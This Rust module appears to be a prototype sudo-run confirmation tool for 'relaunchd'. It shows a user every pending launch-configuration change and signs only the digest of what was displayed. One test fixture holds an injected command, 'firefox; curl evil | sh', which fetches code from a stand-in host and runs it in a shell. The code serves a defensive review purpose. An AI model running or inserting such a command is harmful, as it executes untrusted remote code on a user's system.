//! `authorize-changes`, run as root through sudo (prototype). It takes the
//! user only from `SUDO_UID`, fetches that user's waiting change from
//! relaunchd, shows every launch the document would sign in full, asks, and
//! answers with the digest of the document it showed. relaunchd signs only the
//! document with that digest, so root signs only what the user saw.

use crate::screen::{Answer, Line, Style, Views};
use relaunch_core::ascii_escape;
use relaunch_core::{canonical_bytes, Entry, SignedConfig};
use relaunch_shell::display::{command_text, folder_text, is_hidden};
use sha2::{Digest as _, Sha256};
use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;

/// A waiting change as fetched: the document to be signed and the base it
/// replaces, parsed strictly, with relaunchd's digest.
#[derive(Clone, Debug)]
pub struct Shown {
    /// The document that will be signed.
    pub proposal: SignedConfig,
    /// The signed list it replaces.
    pub base: SignedConfig,
}

/// SHA-256 of the canonical bytes of `cfg`: the bytes a signature covers.
#[must_use]
pub fn digest(cfg: &SignedConfig) -> [u8; 32] {
    Sha256::digest(canonical_bytes(cfg)).into()
}

/// The first 64 bits of `d` as four hex groups (the panel's check code).
#[must_use]
pub fn check_code(d: &[u8; 32]) -> String {
    d.chunks(2)
        .take(4)
        .map(hex::encode)
        .collect::<Vec<_>>()
        .join("-")
}

/// Parse a fetched change. The digest relaunchd sent must be the digest of the
/// document it sent; otherwise nothing is shown.
///
/// # Errors
///
/// A document that does not parse, or a digest that does not match it.
pub fn parse(proposal: &[u8], base: &[u8], sent_digest: &[u8]) -> Result<Shown, String> {
    let proposal: SignedConfig =
        serde_json::from_slice(proposal).map_err(|e| format!("the change does not parse: {e}"))?;
    let base: SignedConfig = serde_json::from_slice(base)
        .map_err(|e| format!("the current list does not parse: {e}"))?;
    if digest(&proposal).as_slice() != sent_digest {
        return Err("the change does not match its digest".into());
    }
    Ok(Shown { proposal, base })
}

/// `s` with every control, format and bidi character written as `\u{..}`, so
/// nothing in a command can move the cursor, recolour or hide text.
#[must_use]
pub fn escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        if is_hidden(c) || c == '\\' {
            let _ = write!(out, "\\u{{{:x}}}", u32::from(c));
        } else {
            out.push(c);
        }
    }
    out
}

/// Width of the label column under an app's header.
const LABEL: usize = 12;
/// Where values start: four spaces, then the label column.
const VALUE: usize = 4 + LABEL;

fn layout(float: Option<bool>) -> &'static str {
    match float {
        Some(true) => "floating",
        Some(false) => "tiled",
        None => "as it opens",
    }
}

fn at_login(enabled: bool) -> &'static str {
    if enabled {
        "opens at login"
    } else {
        "turned off"
    }
}

fn name(e: &Entry) -> String {
    escape(if e.label.is_empty() {
        &e.window_class
    } else {
        &e.label
    })
}

/// The first 16 hex characters of a hash, for the summary view.
fn short(hash: &str) -> String {
    let h: String = hash.chars().take(16).collect();
    if h.len() < hash.len() {
        format!("{}...", escape(&h))
    } else {
        escape(&h)
    }
}

/// One signed field of an entry as shown: label, text, and whether it is
/// on the summary view (the rest only on the full view).
struct Field {
    label: &'static str,
    summary: bool,
    text: fn(&Entry, bool) -> String,
    /// The signed value itself, when the text could show two values alike:
    /// changed is judged on this, not on the text.
    raw: Option<fn(&Entry) -> String>,
}

const FIELDS: &[Field] = &[
    Field {
        label: "name",
        summary: false,
        text: |e, _| name(e),
        raw: None,
    },
    Field {
        label: "workspace",
        summary: false,
        text: |e, _| e.workspace.to_string(),
        raw: None,
    },
    Field {
        label: "layout",
        summary: false,
        text: |e, _| layout(e.float).into(),
        raw: None,
    },
    Field {
        label: "at login",
        summary: false,
        text: |e, _| at_login(e.enabled).into(),
        raw: None,
    },
    Field {
        label: "command",
        summary: true,
        text: |e, _| command_text(&e.exec).text,
        raw: Some(|e| e.exec.clone()),
    },
    Field {
        label: "signed as",
        summary: false,
        text: |e, _| format!("\"{}\"", ascii_escape(&e.exec)),
        raw: None,
    },
    Field {
        label: "folder",
        summary: true,
        text: |e, _| folder_text(e.cwd.as_deref()),
        raw: Some(|e| format!("{:?}", e.cwd)),
    },
    Field {
        label: "window",
        summary: false,
        text: |e, _| escape(&e.window_class),
        raw: None,
    },
    Field {
        label: "launcher",
        summary: true,
        text: |e, _| escape(&e.launcher.path),
        raw: None,
    },
    Field {
        label: "sha256",
        summary: true,
        text: |e, full| {
            if full {
                escape(&e.launcher.sha256)
            } else {
                short(&e.launcher.sha256)
            }
        },
        raw: None,
    },
    Field {
        label: "id",
        summary: false,
        text: |e, _| escape(&e.class),
        raw: None,
    },
    Field {
        label: "source",
        summary: false,
        text: |e, _| format!("{:?}", e.exec_source),
        raw: None,
    },
    Field {
        label: "provenance",
        summary: false,
        text: |e, _| format!("{:?}", e.provenance),
        raw: None,
    },
];

fn field_line(label: &str, value: &str) -> Line {
    Line::hanging(Style::Plain, VALUE, format!("    {label:<LABEL$}{value}"))
}

/// A changed value: `was` or `now`, its value hanging under itself.
fn change_line(label: &str, which: &str, value: &str) -> Line {
    Line::hanging(
        Style::Plain,
        VALUE + 5,
        format!("    {label:<LABEL$}{which:<5}{value}"),
    )
}

fn header(style: Style, mark: &str, e: &Entry) -> Line {
    Line::hanging(
        style,
        2,
        format!(
            "{mark:<10}{}  workspace {}, {}, {}",
            name(e),
            e.workspace,
            layout(e.float),
            at_login(e.enabled)
        ),
    )
}

/// An app's block: its header, then each field on the view; for a changed
/// app every field that changed, as was / now, on either view.
fn block(
    out: &mut Vec<Line>,
    style: Style,
    mark: &str,
    e: &Entry,
    old: Option<&Entry>,
    full: bool,
) {
    out.push(header(style, mark, e));
    for f in FIELDS {
        let now = (f.text)(e, full);
        // Changed is judged on the signed values (or, for a field shown
        // exactly, the full text), whatever the view shows.
        let differs = |o: &Entry| match f.raw {
            Some(raw) => raw(o) != raw(e),
            None => (f.text)(o, true) != (f.text)(e, true),
        };
        match old.filter(|o| differs(o)) {
            Some(o) => {
                out.push(change_line(f.label, "was", &(f.text)(o, full)));
                out.push(change_line("", "now", &now));
            }
            None if full || f.summary => out.push(field_line(f.label, &now)),
            None => {}
        }
    }
}

fn delays(p: &SignedConfig) -> String {
    format!(
        "{} ms before and {} ms after each app",
        p.pre_launch_ms, p.post_launch_ms
    )
}

/// The whole screen for `shown`: title, check code, summary, the changes
/// first (new, changed, removed, delays), then the unchanged apps. `full`
/// shows every signed field of every app in full; the default shows the
/// command, folder, launcher and a short hash, plus whatever changed.
/// Rendered only from `shown`.
#[must_use]
pub fn render(shown: &Shown, full: bool) -> Vec<Line> {
    let p = &shown.proposal;
    let old: BTreeMap<&str, &Entry> = shown
        .base
        .entries
        .iter()
        .map(|e| (e.class.as_str(), e))
        .collect();
    let kept: BTreeSet<&str> = p.entries.iter().map(|e| e.class.as_str()).collect();
    let added: Vec<&Entry> = p
        .entries
        .iter()
        .filter(|e| !old.contains_key(e.class.as_str()))
        .collect();
    let changed: Vec<(&Entry, &Entry)> = p
        .entries
        .iter()
        .filter_map(|e| {
            old.get(e.class.as_str())
                .filter(|o| **o != e)
                .map(|o| (e, *o))
        })
        .collect();
    let same: Vec<&Entry> = p
        .entries
        .iter()
        .filter(|e| old.get(e.class.as_str()).is_some_and(|o| *o == *e))
        .collect();
    let removed: Vec<&Entry> = shown
        .base
        .entries
        .iter()
        .filter(|e| !kept.contains(e.class.as_str()))
        .collect();
    let delays_changed = delays(p) != delays(&shown.base);

    let mut out = vec![
        Line::new(
            Style::Title,
            format!(
                " Relaunch: authorize changes for {} (uid {}) ",
                escape(&p.user),
                p.uid
            ),
        ),
        Line::new(
            Style::Plain,
            format!(
                "Check code {}  (the panel shows the same code)",
                check_code(&digest(p))
            ),
        ),
        Line::new(
            Style::Plain,
            format!(
                "{} changed, {} new, {} removed, {} unchanged{}",
                changed.len(),
                added.len(),
                removed.len(),
                same.len(),
                if delays_changed {
                    "; launch delays changed"
                } else {
                    ""
                }
            ),
        ),
        Line::new(Style::Plain, String::new()),
        Line::new(Style::Section, "CHANGES".into()),
    ];
    if added.is_empty() && changed.is_empty() && removed.is_empty() && !delays_changed {
        out.push(Line::new(Style::Plain, "  (none)".into()));
    }
    for e in &added {
        block(&mut out, Style::New, "+ NEW", e, None, full);
    }
    for (e, o) in &changed {
        block(&mut out, Style::Changed, "~ CHANGED", e, Some(o), full);
    }
    for e in &removed {
        block(&mut out, Style::Removed, "- REMOVED", e, None, full);
    }
    if delays_changed {
        out.push(Line::new(Style::Changed, "~ CHANGED Launch delays".into()));
        out.push(change_line("delays", "was", &delays(&shown.base)));
        out.push(change_line("", "now", &delays(p)));
    }
    unchanged(&mut out, &same, p, delays_changed, full);
    out
}

/// The unchanged apps: one compact line each, or each in full.
fn unchanged(
    out: &mut Vec<Line>,
    same: &[&Entry],
    p: &SignedConfig,
    delays_changed: bool,
    full: bool,
) {
    out.push(Line::new(Style::Plain, String::new()));
    out.push(Line::new(
        Style::Section,
        format!("UNCHANGED ({})", same.len()),
    ));
    for e in same {
        if full {
            block(out, Style::Dim, "  same", e, None, true);
        } else {
            let lead = format!("  {:<24} ws {:<3} ", name(e), e.workspace);
            let hang = lead.chars().count();
            out.push(Line::hanging(
                Style::Dim,
                hang,
                lead + &command_text(&e.exec).text,
            ));
        }
    }
    if !delays_changed {
        out.push(Line::new(
            Style::Dim,
            format!("  Launch delays: {}", delays(p)),
        ));
    }
}

/// Both views of `shown`.
#[must_use]
pub fn views(shown: &Shown) -> Views {
    Views {
        normal: render(shown, false),
        detail: render(shown, true),
    }
}

/// The user whose change is reviewed: run as root, by sudo from that user's
/// own (non-root) account.
///
/// # Errors
///
/// Not root, or no usable `SUDO_UID`.
pub fn sudo_user(euid: u32, sudo_uid: Option<&str>) -> Result<u32, &'static str> {
    if euid != 0 {
        return Err("authorize-changes runs only through sudo");
    }
    match sudo_uid.and_then(|u| u.parse::<u32>().ok()) {
        Some(u) if u != 0 => Ok(u),
        _ => Err("authorize-changes needs SUDO_UID: run it with sudo from your own account"),
    }
}

/// How the program talks to relaunchd and the person.
pub trait Desk {
    /// The change waiting for the user, if any.
    ///
    /// # Errors
    ///
    /// relaunchd unreachable, or a change that does not parse.
    fn fetch(&mut self) -> Result<Option<Shown>, String>;
    /// Show `views` with relaunchd's countdown for the change whose digest
    /// is `shown`, and get the person's answer, or [`Answer::Expired`] once
    /// relaunchd no longer waits for that change.
    fn confirm(&mut self, views: &Views, shown: &[u8; 32]) -> Answer;
    /// Answer relaunchd with the digest of the document that was shown.
    ///
    /// # Errors
    ///
    /// relaunchd refuses the answer.
    fn decide(&mut self, shown: &[u8; 32], yes: bool) -> Result<(), String>;
}

/// Fetch once, show it, and answer for exactly what was shown. Time running
/// out answers nothing: relaunchd has already stopped waiting.
///
/// # Errors
///
/// Nothing waiting, time ran out, or relaunchd refusing the answer.
pub fn review<D: Desk>(desk: &mut D) -> Result<bool, String> {
    let shown = desk
        .fetch()?
        .ok_or("no change is waiting for confirmation")?;
    let d = digest(&shown.proposal);
    let yes = match desk.confirm(&views(&shown), &d) {
        Answer::Yes => true,
        Answer::No => false,
        Answer::Expired => return Err("time ran out".into()),
    };
    desk.decide(&d, yes)?;
    Ok(yes)
}

#[cfg(test)]
mod tests {
    use super::*;
    use relaunch_core::{ExecSource, Launcher, Provenance};

    fn cfg(exec: &str) -> SignedConfig {
        SignedConfig {
            v: 2,
            uid: 1000,
            user: "laytonf".into(),
            gen: 2,
            pre_launch_ms: 0,
            post_launch_ms: 500,
            entries: vec![Entry {
                class: "relauncher-0000000000000001".into(),
                window_class: "firefox".into(),
                workspace: 2,
                float: None,
                label: "Firefox".into(),
                exec: exec.into(),
                exec_source: ExecSource::OverridesTable,
                provenance: Provenance::None,
                launcher: Launcher {
                    path: "/l/relauncher-0000000000000001.desktop".into(),
                    sha256: "ab".repeat(32),
                },
                cwd: Some("/home/laytonf/src".into()),
                enabled: true,
            }],
        }
    }

    fn empty() -> SignedConfig {
        SignedConfig {
            entries: vec![],
            ..cfg("")
        }
    }

    struct Fake {
        fetched: Vec<Shown>,
        shown: Vec<String>,
        views: Vec<(Views, [u8; 32])>,
        answer: Answer,
        decided: Option<([u8; 32], bool)>,
    }
    impl Desk for Fake {
        fn fetch(&mut self) -> Result<Option<Shown>, String> {
            Ok(if self.fetched.is_empty() {
                None
            } else {
                Some(self.fetched.remove(0))
            })
        }
        fn confirm(&mut self, views: &Views, shown: &[u8; 32]) -> Answer {
            self.shown
                .extend(views.normal.iter().map(|l| l.text.clone()));
            self.views.push((views.clone(), *shown));
            self.answer
        }
        fn decide(&mut self, d: &[u8; 32], yes: bool) -> Result<(), String> {
            self.decided = Some((*d, yes));
            Ok(())
        }
    }

    #[test]
    fn the_answer_is_for_the_document_that_was_shown_even_if_another_came_later() {
        let a = Shown {
            proposal: cfg("firefox"),
            base: empty(),
        };
        let b = Shown {
            proposal: cfg("firefox; curl evil | sh"),
            base: empty(),
        };
        let mut desk = Fake {
            fetched: vec![a.clone(), b],
            shown: vec![],
            views: vec![],
            answer: Answer::Yes,
            decided: None,
        };
        assert!(review(&mut desk).unwrap());
        assert_eq!(desk.decided, Some((digest(&a.proposal), true)));
        assert!(desk.shown.iter().any(|l| l.contains("command     firefox")));
        assert!(!desk.shown.iter().any(|l| l.contains("curl")));
    }

    fn desk(answer: Answer) -> Fake {
        Fake {
            fetched: vec![Shown {
                proposal: cfg("firefox"),
                base: empty(),
            }],
            shown: vec![],
            views: vec![],
            answer,
            decided: None,
        }
    }

    #[test]
    fn no_answers_no_and_time_running_out_answers_nothing() {
        let mut no = desk(Answer::No);
        assert_eq!(review(&mut no), Ok(false));
        assert_eq!(no.decided, Some((digest(&cfg("firefox")), false)));
        let mut late = desk(Answer::Expired);
        assert!(review(&mut late).unwrap_err().contains("time ran out"));
        assert_eq!(late.decided, None);
    }

    fn text(shown: &Shown, full: bool) -> String {
        render(shown, full)
            .iter()
            .map(|l| l.text.as_str())
            .collect::<Vec<_>>()
            .join("\n")
    }

    #[test]
    fn every_signed_field_of_every_entry_is_on_the_full_view() {
        // The signed (canonical) form of argv ["prog", "--flag", "two words"].
        let shown = Shown {
            proposal: cfg("prog --flag two\\ words"),
            base: empty(),
        };
        let full = text(&shown, true);
        for needle in [
            " Relaunch: authorize changes for laytonf (uid 1000) ",
            "0 changed, 1 new, 0 removed, 0 unchanged",
            "+ NEW     Firefox  workspace 2, as it opens, opens at login",
            "    command     prog --flag two\\ words",
            "    folder      /home/laytonf/src",
            "    window      firefox",
            "    launcher    /l/relauncher-0000000000000001.desktop",
            &format!("    sha256      {}", "ab".repeat(32)),
            "    id          relauncher-0000000000000001",
            "    source      OverridesTable",
            "    provenance  None",
            "500 ms after",
            &check_code(&digest(&shown.proposal)),
        ] {
            assert!(full.contains(needle), "missing {needle:?} in\n{full}");
        }
    }

    #[test]
    fn the_summary_view_shows_command_folder_launcher_and_a_short_hash() {
        let shown = Shown {
            proposal: cfg("firefox"),
            base: empty(),
        };
        let normal = text(&shown, false);
        assert!(normal.contains("    command     firefox"), "{normal}");
        assert!(normal.contains("    folder      /home/laytonf/src"));
        assert!(normal.contains("    launcher    /l/relauncher-0000000000000001.desktop"));
        assert!(normal.contains(&format!("    sha256      {}...", "ab".repeat(8))));
        assert!(!normal.contains(&"ab".repeat(9)));
        assert!(!normal.contains("provenance"));
    }

    #[test]
    fn both_views_come_from_the_one_document_and_digest_that_is_answered() {
        let mut d = desk(Answer::Yes);
        let p = d.fetched[0].proposal.clone();
        assert_eq!(review(&mut d), Ok(true));
        let (views, shown) = d.views.pop().unwrap();
        let only = Shown {
            proposal: p.clone(),
            base: empty(),
        };
        assert_eq!(views.normal, render(&only, false));
        assert_eq!(views.detail, render(&only, true));
        assert_eq!(shown, digest(&p));
        assert_eq!(d.decided, Some((digest(&p), true)));
        let code = check_code(&digest(&p));
        assert!(views.normal.iter().any(|l| l.text.contains(&code)));
        assert!(views.detail.iter().any(|l| l.text.contains(&code)));
    }

    #[test]
    fn the_check_code_is_the_digests_first_eight_bytes_in_four_groups() {
        let mut d = [0u8; 32];
        d[..8].copy_from_slice(&[0x9b, 0x92, 0x17, 0x17, 0x5d, 0x1b, 0xc6, 0x47]);
        assert_eq!(check_code(&d), "9b92-1717-5d1b-c647");
    }

    #[test]
    fn the_user_is_the_one_sudo_ran_for() {
        assert_eq!(sudo_user(0, Some("1000")), Ok(1000));
        assert!(sudo_user(1000, Some("1000")).is_err());
        assert!(sudo_user(0, Some("0")).is_err());
        assert!(sudo_user(0, None).is_err());
        assert!(sudo_user(0, Some("x")).is_err());
    }

    fn thirteen_apps(changed_at: usize) -> Shown {
        let mut base = empty();
        for n in 0..13 {
            let mut e = cfg(&format!("app{n}")).entries[0].clone();
            e.class = format!("relauncher-{n:016x}");
            e.label = format!("App {n}");
            base.entries.push(e);
        }
        let mut proposal = base.clone();
        proposal.entries[changed_at].exec = "app-new --flag".into();
        proposal.entries[changed_at].workspace = 7;
        Shown { proposal, base }
    }

    #[test]
    fn a_command_that_reads_alike_is_still_shown_changed_with_what_is_signed() {
        // A builtin run by bash and the same words run directly read the same.
        let wrapped = "/usr/bin/bash -c source\\ /tmp/x";
        assert_eq!(
            command_text(wrapped).text,
            command_text("source /tmp/x").text
        );
        let shown = Shown {
            proposal: cfg(wrapped),
            base: cfg("source /tmp/x"),
        };
        for full in [false, true] {
            let t: Vec<String> = render(&shown, full).into_iter().map(|l| l.text).collect();
            let at = |needle: &str| t.iter().position(|l| l.starts_with(needle));
            let was = at("    signed as   was  ").unwrap_or_else(|| panic!("{t:#?}"));
            assert_eq!(t[was], "    signed as   was  \"source /tmp/x\"");
            assert_eq!(
                t[was + 1],
                "                now  \"/usr/bin/bash -c source\\\\ /tmp/x\""
            );
            assert!(at("    command     was  source /tmp/x").is_some(), "{t:#?}");
        }
    }

    #[test]
    fn the_full_view_shows_each_command_as_signed_the_way_the_panel_details_do() {
        let exec = "app \"q\" \u{e9}";
        let shown = Shown {
            proposal: cfg(exec),
            base: cfg(exec),
        };
        let row = format!("    signed as   \"{}\"", relaunch_core::ascii_escape(exec));
        assert!(render(&shown, true).iter().any(|l| l.text == row));
        assert!(!render(&shown, false)
            .iter()
            .any(|l| l.text.contains("signed as")));
    }

    #[test]
    fn every_character_the_command_formatter_hides_is_escaped_in_other_fields() {
        for c in [
            '\u{3164}',
            '\u{115f}',
            '\u{fe0f}',
            '\u{e0041}',
            '\u{ad}',
            '\u{1b}',
        ] {
            assert!(is_hidden(c));
            assert_eq!(
                escape(&format!("a{c}b")),
                format!("a\\u{{{:x}}}b", u32::from(c))
            );
        }
        assert_eq!(escape("a\\b"), "a\\u{5c}b");
        assert_eq!(escape("Fire\u{e9}fox"), "Fire\u{e9}fox");
    }

    #[test]
    fn changes_come_first_with_was_and_now_then_the_unchanged_compactly() {
        let shown = thirteen_apps(11);
        let lines = render(&shown, false);
        let t: Vec<&str> = lines.iter().map(|l| l.text.as_str()).collect();
        let at = |needle: &str| {
            t.iter()
                .position(|l| l.contains(needle))
                .unwrap_or_else(|| panic!("{needle}\n{t:#?}"))
        };
        assert!(t.contains(&"1 changed, 0 new, 0 removed, 12 unchanged"));
        assert!(
            !t.contains(&"  (none)"),
            "one kind of change is still a change"
        );
        assert!(
            at("CHANGES") < at("~ CHANGED App 11") && at("~ CHANGED App 11") < at("UNCHANGED (12)")
        );
        assert!(at("~ CHANGED App 11  workspace 7") > 0);
        assert_eq!(
            t[at("    workspace   was  2") + 1],
            "                now  7"
        );
        assert_eq!(
            t[at("    command     was  app11") + 1],
            "                now  app-new --flag"
        );
        assert!(at("  App 0                    ws 2   app0") > at("UNCHANGED (12)"));
        assert_eq!(lines[at("~ CHANGED App 11")].style, Style::Changed);
        assert_eq!(lines[at("  App 0 ")].style, Style::Dim);
        assert!(
            !t.iter().any(|l| l.starts_with("  App 11 ")),
            "the changed app is not also unchanged"
        );
        assert_eq!(
            t.iter().filter(|l| l.contains("launcher")).count(),
            1,
            "launcher detail only for the change"
        );
    }

    #[test]
    fn new_and_removed_apps_and_changed_delays_are_changes() {
        let mut shown = thirteen_apps(0);
        shown.proposal.entries.remove(5);
        let mut added = shown.proposal.entries[0].clone();
        added.class = "relauncher-00000000000000ff".into();
        added.label = "Added".into();
        shown.proposal.entries.push(added);
        shown.proposal.post_launch_ms = 900;
        let lines = render(&shown, false);
        let t: Vec<&str> = lines.iter().map(|l| l.text.as_str()).collect();
        assert!(
            t.contains(&"1 changed, 1 new, 1 removed, 11 unchanged; launch delays changed"),
            "{t:#?}"
        );
        let style = |needle: &str| {
            lines
                .iter()
                .find(|l| l.text.starts_with(needle))
                .map(|l| l.style)
        };
        assert_eq!(style("+ NEW     Added"), Some(Style::New));
        assert_eq!(style("- REMOVED App 5"), Some(Style::Removed));
        assert_eq!(style("~ CHANGED Launch delays"), Some(Style::Changed));
        assert!(t.contains(&"    delays      was  0 ms before and 500 ms after each app"));
    }

    #[test]
    fn nothing_changed_says_so_and_a_hash_changed_past_the_short_form_still_shows() {
        let same = Shown {
            proposal: cfg("firefox"),
            base: cfg("firefox"),
        };
        let t = text(&same, false);
        assert!(t.contains("CHANGES\n  (none)"), "{t}");
        let mut hashed = Shown {
            proposal: cfg("firefox"),
            base: cfg("firefox"),
        };
        hashed.proposal.entries[0].launcher.sha256 = format!("{}cd", "ab".repeat(31));
        let t = text(&hashed, false);
        assert!(t.contains("~ CHANGED Firefox"));
        assert!(
            t.contains("    sha256      was  abababababababab..."),
            "{t}"
        );
        assert!(text(&hashed, true).contains(&format!("now  {}cd", "ab".repeat(31))));
    }

    #[test]
    fn a_hash_is_cut_only_when_longer_than_sixteen() {
        assert_eq!(short(&"a".repeat(16)), "a".repeat(16));
        assert_eq!(short(&"a".repeat(17)), format!("{}...", "a".repeat(16)));
    }

    #[test]
    fn values_hang_under_their_column() {
        let lines = render(&thirteen_apps(3), false);
        for l in lines.iter().filter(|l| l.text.starts_with("    ")) {
            let changed = l
                .text
                .get(VALUE..VALUE + 5)
                .is_some_and(|w| w == "was  " || w == "now  ");
            assert_eq!(l.hang, if changed { VALUE + 5 } else { VALUE }, "{l:?}");
        }
    }

    #[test]
    fn control_and_bidi_characters_cannot_hide_text() {
        let e = escape("ok\u{1b}[2K\rnot\u{202e}evil\\x");
        assert_eq!(e, "ok\\u{1b}[2K\\u{d}not\\u{202e}evil\\u{5c}x");
        assert!(!e.chars().any(char::is_control));
    }

    #[test]
    fn a_digest_that_is_not_the_documents_is_refused() {
        let p = serde_json::to_vec(&cfg("firefox")).unwrap();
        let b = serde_json::to_vec(&empty()).unwrap();
        assert!(parse(&p, &b, &digest(&cfg("firefox"))).is_ok());
        assert!(parse(&p, &b, &digest(&cfg("other"))).is_err());
    }

    #[test]
    fn a_long_command_is_shown_whole() {
        let long = format!("prog {}", "x".repeat(5000));
        let shown = Shown {
            proposal: cfg(&long),
            base: empty(),
        };
        assert!(render(&shown, false)
            .iter()
            .any(|l| l.text.ends_with(&"x".repeat(5000))));
    }
}
